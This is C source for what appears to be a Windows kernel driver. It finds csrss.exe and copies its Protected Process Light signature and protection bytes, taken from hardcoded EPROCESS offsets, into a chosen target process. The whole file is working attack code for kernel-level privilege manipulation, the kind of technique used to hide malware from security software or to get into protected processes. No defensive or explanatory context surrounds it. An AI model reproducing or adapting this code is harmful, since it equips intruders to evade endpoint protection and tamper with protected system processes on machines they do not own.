#include <ntifs.h>
#include <ntddk.h>

NTSTATUS StealProcessPermissions(UINT64 SourcePid, UINT64 TargetPid)
{
    PEPROCESS SourceProcess = NULL;
    PEPROCESS TargetProcess = NULL;
    NTSTATUS Status = STATUS_UNSUCCESSFUL;

    Status = PsLookupProcessByProcessId((HANDLE)SourcePid, &SourceProcess);
    if (!NT_SUCCESS(Status))
        return Status;

    Status = PsLookupProcessByProcessId((HANDLE)TargetPid, &TargetProcess);
    if (!NT_SUCCESS(Status))
    {
        ObDereferenceObject(SourceProcess);
        return Status;
    }

    ULONG_PTR SourceAddr = (ULONG_PTR)SourceProcess;
    ULONG_PTR TargetAddr = (ULONG_PTR)TargetProcess;

    
    ULONG ProtectionOffset = 0x87A;
    ULONG SignatureLevelOffset = 0x878;

    
    BYTE SourceSignature = *(BYTE*)(SourceAddr + SignatureLevelOffset);
    BYTE SourceSectionSig = *(BYTE*)(SourceAddr + SignatureLevelOffset + 0x1);
    *(BYTE*)(TargetAddr + SignatureLevelOffset) = SourceSignature;
    *(BYTE*)(TargetAddr + SignatureLevelOffset + 0x1) = SourceSectionSig;

    
    BYTE SourceProtection = *(BYTE*)(SourceAddr + ProtectionOffset);
    *(BYTE*)(TargetAddr + ProtectionOffset) = SourceProtection;

    
    BYTE SourceFlags2 = *(BYTE*)(SourceAddr + ProtectionOffset - 0x2);
    *(BYTE*)(TargetAddr + ProtectionOffset - 0x2) = SourceFlags2;

    
    ULONG ExtraProtFlagsOffset = 0x87C;
    BYTE SourceExtraFlags = *(BYTE*)(SourceAddr + ExtraProtFlagsOffset);
    *(BYTE*)(TargetAddr + ExtraProtFlagsOffset) = SourceExtraFlags;

    ObDereferenceObject(SourceProcess);
    ObDereferenceObject(TargetProcess);

    return STATUS_SUCCESS;
}

NTSTATUS FindPPLProcess(PWCHAR ProcessName, PUINT64 FoundPid)
{
    PEPROCESS Process = NULL;

    for (UINT64 Pid = 4; Pid < 0x100000; Pid += 4)
    {
        NTSTATUS Status = PsLookupProcessByProcessId((HANDLE)Pid, &Process);
        if (!NT_SUCCESS(Status))
            continue;

        ULONG_PTR ProcessAddr = (ULONG_PTR)Process;
        ULONG ProtectionOffset = 0x87A;
        BYTE ProtectionByte = *(BYTE*)(ProcessAddr + ProtectionOffset);

        
        BOOLEAN IsPPL = (ProtectionByte & 0x10) != 0;

        if (IsPPL)
        {
            PUNICODE_STRING ImageName = NULL;
            Status = SeLocateProcessImageName(Process, &ImageName);

            if (NT_SUCCESS(Status) && ImageName)
            {
                if (wcsstr(ImageName->Buffer, ProcessName))
                {
                    *FoundPid = Pid;
                    ExFreePool(ImageName);
                    ObDereferenceObject(Process);
                    return STATUS_SUCCESS;
                }
                ExFreePool(ImageName);
            }
        }

        ObDereferenceObject(Process);
    }

    return STATUS_NOT_FOUND;
}

NTSTATUS ElevateToPPL(UINT64 TargetPid)
{
    
    UINT64 PplSourcePid = 0;
    NTSTATUS Status = FindPPLProcess(L"csrss.exe", &PplSourcePid);
    if (!NT_SUCCESS(Status))
        return Status;

    
    return StealProcessPermissions(PplSourcePid, TargetPid);
}